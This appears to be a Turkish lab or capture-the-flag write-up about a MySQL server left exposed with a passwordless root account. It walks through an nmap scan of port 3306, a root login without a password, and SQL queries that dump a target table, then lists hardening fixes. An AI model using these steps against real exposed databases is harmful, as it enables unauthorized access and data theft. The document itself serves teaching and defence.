Dış ağa açık bırakılmış ve parolasız erişime izin veren MySQL veritabanı zafiyetini gösteren senaryo: <br>
Misconfiguration - Yanlış Yapılandırma (Veritabanı servisinin dış dünyaya açık olması ve yönetici hesabının parolasız bırakılması)

1) Hedefi tarayıp açık veritabanı portunu tespit et: <br>
`nmap -p 3306 <Hedef_Ip>` <br>
Taramada `3306` portunun `open` (açık) ve servisin `mysql` olduğu tespit edildi.

2) Yetkili hesapla (root) parolasız olarak MySQL servisine bağlan: <br>
`mysql -h <Hedef_Ip> -u root` <br>
Parola koruması olmadığı için doğrudan veritabanı yönetim paneline erişim sağlandı.

3) Sunucudaki veritabanlarını listele ve hedef veritabanını seç: <br>
* Tüm veritabanlarını görüntüle: `SHOW DATABASES;` <br>
* Sistem veritabanları dışındaki hedef veritabanına giriş yap: `USE detective_inspector;`

4) Tabloları incele ve SQL sorgularıyla verilere ulaş: <br>
* Seçili veritabanındaki tabloları listele: `SHOW TABLES;` (`hacker_list` tablosu tespit edildi) <br>
* Tablodaki tüm kayıtları görüntüle: `SELECT * FROM hacker_list;` <br>
* Belirli bir kaydı filtrelemek için: `SELECT * FROM hacker_list WHERE sutun_adi = 'aranan_deger';`

---

Çözüm Önerisi (Zafiyet Nasıl Kapatılır?): <br>
1- Yönetici (`root`) dahil tüm veritabanı kullanıcılarına mutlaka güçlü ve karmaşık parolalar atanmalıdır. <br>
2- MySQL yapılandırma dosyasından (`my.cnf` / `mysqld.cnf`) `bind-address = 127.0.0.1` ayarı yapılarak veritabanının sadece yerel sunucudan erişilebilir olması sağlanmalıdır. <br>
3- Güvenlik duvarı (Firewall) üzerinden `3306` numaralı port dış internete kapatılmalı, yalnızca yetkili uygulama sunucularının IP adreslerine izin verilmelidir. <br>
4- Uygulamalar için `root` hesabı yerine sadece ihtiyaç duyduğu tablolara erişebilen kısıtlı yetkilere sahip özel kullanıcılar oluşturulmalıdır.

<img width="1082" height="745" alt="Ekran görüntüsü 2026-12-06 232557" src="https://github.com/user-attachments/assets/a304d507-65ff-4585-b948-238fad9c5fca" />
<img width="1140" height="752" alt="Ekran görüntüsü 2026-12-06 232623" src="https://github.com/user-attachments/assets/d58dd7e5-71bd-4c8f-8e78-7811ae3cc7e3" />
